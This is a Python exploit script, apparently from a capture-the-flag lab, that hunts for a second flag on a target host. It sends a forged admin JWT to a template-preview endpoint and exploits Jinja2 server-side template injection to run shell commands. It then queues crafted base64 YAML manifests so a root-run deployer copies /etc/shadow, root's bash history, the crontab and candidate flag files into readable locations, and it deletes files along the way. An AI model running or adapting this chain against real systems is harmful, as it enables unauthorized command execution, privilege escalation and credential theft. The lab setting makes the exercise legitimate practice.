#!/usr/bin/env python3
"""Locate + read flag 2 via the confirmed root-file-read primitive (ink-deployer
`template` action, unrestricted src). Batch many candidate paths in one tick."""
import json, time, base64, importlib.util
spec = importlib.util.spec_from_file_location("mfetch", "mfetch.py")
mf = importlib.util.module_from_spec(spec); spec.loader.exec_module(mf)
H = "app.journal.secdojo"; FORGED = open("forged_admin.jwt").read().strip()

def ssti(cmd):
    body = json.dumps({"template": "{{ cycler.__init__.__globals__.os.popen(c).read() }}", "context": {"c": cmd}})
    _, b = mf.http("POST", "/admin/template/preview", H,
                   {"Authorization": "Bearer " + FORGED, "Content-Type": "application/json"}, body)
    try: return json.loads(b).get("rendered", b.decode("latin1"))
    except Exception: return b.decode("latin1")

D = "/opt/inkdrop/deploy"
cands = {
 "flagtxt": "/root/flag.txt", "flag": "/root/flag", "dotflag": "/root/.flag",
 "proof": "/root/proof.txt", "user": "/root/user.txt", "rootroot": "/root/root.txt",
 "slashflag": "/flag", "slashflagtxt": "/flag.txt", "optflag": "/root/flag2.txt",
 "hist": "/root/.bash_history", "roottab": "/var/spool/cron/crontabs/root",
 "shadow": "/etc/shadow", "rootprofile": "/root/.profile", "readme": "/root/README.txt",
}
def man(n, src):
    y=f'name: "t2_{n}"\nversion: "1.0.0"\nactions:\n  - type: template\n    src: {json.dumps(src)}\n    dest: {json.dumps(D+"/o_"+n)}\n    vars: {{}}\n'
    return base64.b64encode(y.encode()).decode()

print("[*] clean old outputs + queue candidate reads")
ssti(f"rm -f {D}/o_* {D}/out_* 2>&1")
for n, src in cands.items():
    ssti(f"echo {man(n,src)} | base64 -d > {D}/queue/t2_{n}.yaml")
print(ssti(f"ls {D}/queue"))

flag=None
for i in range(13):
    time.sleep(10)
    out = ssti(f"for f in {D}/o_*; do echo \"## ${{f##*/}}\"; cat \"$f\" 2>/dev/null; echo; done 2>/dev/null")
    if "##" in out:
        print(f"--- t+{(i+1)*10}s ---\n{out.strip()[:900]}")
    else:
        print(f"  t+{(i+1)*10}s: nothing yet")
    if "flag_" in out:
        flag=out; break
    if i==8:
        print("LOG:", ssti("tail -16 /var/log/ink-deployer.log 2>&1").strip()[-900:])

print("\n===== RESULT =====")
if flag:
    import re
    m=re.findall(r'flag_[0-9a-f_]+', flag)
    print("FLAG2 candidates:", set(m))
    print(flag.strip()[:1500])
else:
    print(ssti(f"ls -la {D}/o_* 2>&1; echo ==LOG; tail -16 /var/log/ink-deployer.log 2>&1").strip()[-1500:])
